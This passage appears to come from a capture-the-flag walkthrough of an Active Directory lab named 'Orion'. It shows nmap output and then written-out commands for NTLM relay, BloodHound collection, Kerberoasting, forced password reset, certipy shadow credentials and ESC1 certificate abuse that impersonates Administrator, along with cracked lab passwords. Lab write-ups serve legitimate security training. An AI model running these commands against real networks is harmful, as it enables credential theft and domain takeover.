| BgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAwbXMreSEsH7wSWYfyXpG8WtqdRRe
| qBHxzKJsRFH6na016vkfwmmx3/klu/31UTzo0rG30uOyXzd3YrxFuzC6YMzXHnBx
| DZpc1BJjz2Y26r1jA5xeja8cN3gzq368ywBUds2AFOf664AMRCPi0aUZOttlykhm
| Mq13e/xOQq74aJPHtky4e60fafgVN7Efr3JvUzyq8o00ks61PzBpBeOE10yMp0fq
| RJ9VVjkyBD7cVKJ4evaEJ7OEDVFZjwvJ4qhFmlG3fwZlrNDURRrW5IFONAtgUmvj
| xZbQHvZzS3aq10XEZslNEjnniVbENg910ZqiuU920mbqKd9EbIaAJBrYKQIDAQAB
| oyQwIjATBgNVHSUEDDAKBggrBgEFBQcDATALBgNVHQ8EBAMCBDAwDQYJKoZIhvcN
| AQELBQADggEBAD3lCqIt0mJPDJdCIFDkedJYCG7jJy9uDKS3lUkAs4LkoMvD+JzQ
| HCikDcZryM+59VbtLtVjWFmgPv6ZnqvkdjIGcE2xiRl3HAIJM3TObGu491Y+UR0f
| 74sduW02wdkVzpABK2iRSFhSZvtnroI2iUnnV0p7JiDbj5pbO7ZiDXgfBXCK05Tz
| xev93Uesy5KJoVVkDoAZoeuF5yD7dAcb65b6dhHHBmf+Elt57yYaSnH3bVbYeFzI
| OCOy97Ou67xNsaeMzutXg7bmGjj4roglG5C7ajpB0e5nt40IkDjSIITbUVfOq8aY
| TWZUXHHcmh36PxSWRAA5wjAZlom2BYXdg1o=
|_-----END CERTIFICATE-----
5985/tcp  open  http          syn-ack ttl 127 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
49668/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49676/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port3389-TCP:V=7.99%I=7%D=12/11%Time=6B1C4ED7%P=x86_64-pc-linux-gnu%r(T
SF:erminalServerCookie,13,"\x03\0\0\x13\x0e\xd0\0\0\x124\0\x02\?\x08\0\x02
SF:\0\0\0");
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| nbstat: NetBIOS name: WS-IT, NetBIOS user: <unknown>, NetBIOS MAC: 0a:ff:d4:e2:58:d3 (unknown)
| Names:
|   WS-IT<00>            Flags: <unique><active>
|   ORION<00>            Flags: <group><active>
|   WS-IT<20>            Flags: <unique><active>
| Statistics:
|   0a ff d4 e2 58 d3 00 00 00 00 00 00 00 00 00 00 00
|   00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
|_  00 00 00 00 00 00 00 00 00 00 00 00 00 00
|_clock-skew: mean: 0s, deviation: 0s, median: -1s
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
| smb2-time: 
|   date: 2026-12-11T19:29:10
|_  start_date: N/A
| p2p-conficker: 
|   Checking for Conficker.C or higher...
|   Check 1 (port 11095/tcp): CLEAN (Timeout)
|   Check 2 (port 46690/tcp): CLEAN (Timeout)
|   Check 3 (port 46110/udp): CLEAN (Timeout)
|   Check 4 (port 40202/udp): CLEAN (Timeout)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked

Read data files from: /usr/share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Fri Dec 11 14:29:52 2026 -- 1 IP address (1 host up) scanned in 102.65 seconds
```

### SMB Enumeration (IT Workstation)

![SMB Enumeration (IT Workstation) - Orion walkthrough, screenshot 1](image.png){: width="941" height="248" }

![SMB Enumeration (IT Workstation) - Orion walkthrough, screenshot 2](image-1.png){: width="781" height="354" }

#### NTLM Relay Attack (IT Workstation)

```jsx
nxc smb 10.0.0.6 -u 'Guest' -p '' -M slinky -o SERVER=192.168.211.2 NAME=hello
```

![NTLM Relay Attack (IT Workstation) - Orion walkthrough, screenshot 3](image-2.png){: width="946" height="278" }

![NTLM Relay Attack (IT Workstation) - Orion walkthrough, screenshot 4](image-3.png){: width="1920" height="252" }

#### Cracking the Hash

![Cracking the Hash - Orion walkthrough, screenshot 5](image-4.png){: width="942" height="376" }

Updated Credentials `b.williams:williams123`.

Now Lets see what `b.williams` have access to.

![Cracking the Hash - Orion walkthrough, screenshot 6](image-5.png){: width="946" height="250" }

![Cracking the Hash - Orion walkthrough, screenshot 7](image-6.png){: width="948" height="173" }

![Cracking the Hash - Orion walkthrough, screenshot 8](image-7.png){: width="705" height="210" }

Downloading all the pdf files, but nothing suspicious found here. Also tried to upload the files but failed to upload. 

![Cracking the Hash - Orion walkthrough, screenshot 9](image-8.png){: width="951" height="396" }

No Winrm Access available here.

![Cracking the Hash - Orion walkthrough, screenshot 10](image-9.png){: width="942" height="200" }

# Dead End

For me here it was a dead end, but the nxc scan on DC let’s me find b.williams access.

![Dead End - Orion walkthrough, screenshot 11](image-10.png){: width="939" height="222" }

## Bloodhound Exfiltration

Exfiltrate the DC data via bloodhound-python.

```jsx
bloodhound-python -u 'b.williams' -p 'williams123' -d 'orion.local' -ns 10.0.0.5 -c ALL --zip --dns-tcp
```

![Bloodhound Exfiltration - Orion walkthrough, screenshot 12](image-11.png){: width="946" height="423" }

![Bloodhound Exfiltration - Orion walkthrough, screenshot 13](image-12.png){: width="1640" height="910" }

Nothing serious found let’s exfiltrate all the users in DC via nxc.

![Bloodhound Exfiltration - Orion walkthrough, screenshot 14](image-13.png){: width="943" height="410" }

Now trying ASRepRoasting and Kerberoasting

### AsRep Roasting Failed

![AsRep Roasting Failed - Orion walkthrough, screenshot 15](image-14.png){: width="783" height="269" }

### Kerberoasting - Success

![Kerberoasting - Success - Orion walkthrough, screenshot 16](image-15.png){: width="959" height="542" }

#### Cracking Kerberos Ticket

![Cracking Kerberos Ticket - Orion walkthrough, screenshot 17](image-16.png){: width="939" height="345" }

![Cracking Kerberos Ticket - Orion walkthrough, screenshot 18](image-17.png){: width="847" height="193" }

updated credentials = `svc-onboarding:password2510` 

Let’s enumerate Bloodhound.

Svc-onboarding has force password change over the following users:

`d.brooks` , `s.mitchell` , `j.carter` .

![Cracking Kerberos Ticket - Orion walkthrough, screenshot 19](image-18.png){: width="1163" height="796" }

Let’s enumerate all and analyze which user will give us better access.

![Cracking Kerberos Ticket - Orion walkthrough, screenshot 20](image-19.png){: width="1625" height="879" }

![Cracking Kerberos Ticket - Orion walkthrough, screenshot 21](image-20.png){: width="1215" height="472" }

Ok we are going with s.mitchell user.

![Cracking Kerberos Ticket - Orion walkthrough, screenshot 22](image-21.png){: width="1085" height="437" }

### Password Change

![Password Change - Orion walkthrough, screenshot 23](image-22.png){: width="1597" height="632" }

```jsx
net rpc password "s.mitchell" "newP@ssword2022" -U "orion.local"/"svc-onboarding"%"password2510" -S "DC01.orion.local"
```

![Password Change - Orion walkthrough, screenshot 24](image-23.png){: width="941" height="111" }

We will go with m.white user.

![Password Change - Orion walkthrough, screenshot 25](image-24.png){: width="1206" height="555" }

![Password Change - Orion walkthrough, screenshot 26](image-25.png){: width="1097" height="580" }

Ok, let me get this straight so `m.white`  is a member of WS-IT Remote Access (Winrm). So hypothetically if we change the password we will have winrm access of Workstation IT.

Time for Targetted kerberoasting.

![Password Change - Orion walkthrough, screenshot 27](image-26.png){: width="1373" height="427" }

TargettedKerberoasting Failed

![Password Change - Orion walkthrough, screenshot 28](image-27.png){: width="941" height="389" }

Let’s try different approach because auth is very strong let’s perform certificate attacks. It is not a hunch in the bloodhound there is a mention of shadow credentials attack via certipy-ad.

```jsx
certipy-ad shadow auto \ 
  -u 's.mitchell@orion.local' \
  -p 'newP@ssword2022' \
  -account m.white \ 
  -dc-ip 10.0.0.5
```

![Password Change - Orion walkthrough, screenshot 29](image-28.png){: width="952" height="457" }

Just as i imagined we were told to go DC and perform certain attacks just to take Workstation access.

![Password Change - Orion walkthrough, screenshot 30](image-29.png){: width="946" height="119" }

## Shell as M.White (It Workstation)

![Shell as M.White (It Workstation) - Orion walkthrough, screenshot 31](image-30.png){: width="945" height="287" }

![Shell as M.White (It Workstation) - Orion walkthrough, screenshot 32](image-31.png){: width="863" height="684" }

# Privilege Escalation to access DC

In the history file while logged in as m.white in workstation. we found m.reeves creentials.

![Privilege Escalation to access DC - Orion walkthrough, screenshot 33](image-32.png){: width="949" height="280" }

Damn! we got something big.

![Privilege Escalation to access DC - Orion walkthrough, screenshot 34](image-33.png){: width="942" height="238" }

Let’s try to take 

![Privilege Escalation to access DC - Orion walkthrough, screenshot 35](image-34.png){: width="932" height="140" }

![Privilege Escalation to access DC - Orion walkthrough, screenshot 36](image-35.png){: width="947" height="264" }

![Privilege Escalation to access DC - Orion walkthrough, screenshot 37](image-36.png){: width="946" height="520" }

![Privilege Escalation to access DC - Orion walkthrough, screenshot 38](image-37.png){: width="657" height="218" }

Meaning 

![Privilege Escalation to access DC - Orion walkthrough, screenshot 39](image-38.png){: width="842" height="215" }

Because WinRm took too much time to download, lets trying download it via smbclient.

![Privilege Escalation to access DC - Orion walkthrough, screenshot 40](image-39.png){: width="841" height="465" }

![Privilege Escalation to access DC - Orion walkthrough, screenshot 41](image-40.png){: width="908" height="233" }

Found Nothing so trying to search a different Share, because i was unable to find anything.

![Privilege Escalation to access DC - Orion walkthrough, screenshot 42](image-41.png){: width="694" height="231" }

Found svc-pki credentials `Pki@Orion2026!` .

![Privilege Escalation to access DC - Orion walkthrough, screenshot 43](image-42.png){: width="859" height="433" }

![Privilege Escalation to access DC - Orion walkthrough, screenshot 44](image-43.png){: width="947" height="97" }

![Privilege Escalation to access DC - Orion walkthrough, screenshot 45](image-44.png){: width="1637" height="809" }

Startiing Certificate Attacks. ESC 1 vulnerable

![Privilege Escalation to access DC - Orion walkthrough, screenshot 46](image-45.png){: width="944" height="255" }

![Privilege Escalation to access DC - Orion walkthrough, screenshot 47](image-46.png){: width="941" height="271" }

```jsx
certipy-ad req -u 'svc-pki@orion.local' -p 'Pki@Orion2026!' -dc-ip 10.0.0.5 -ca orion-DC01-CA -target 'dc01.orion.local' -template 'OrionAuth' -upn 'Administrator@orion.local' -debug
```

![Privilege Escalation to access DC - Orion walkthrough, screenshot 48](image-47.png){: width="891" height="538" }

![Privilege Escalation to access DC - Orion walkthrough, screenshot 49](image-48.png){: width="955" height="262" }

![Privilege Escalation to access DC - Orion walkthrough, screenshot 50](image-49.png){: width="950" height="290" }

![Privilege Escalation to access DC - Orion walkthrough, screenshot 51](image-50.png){: width="950" height="290" }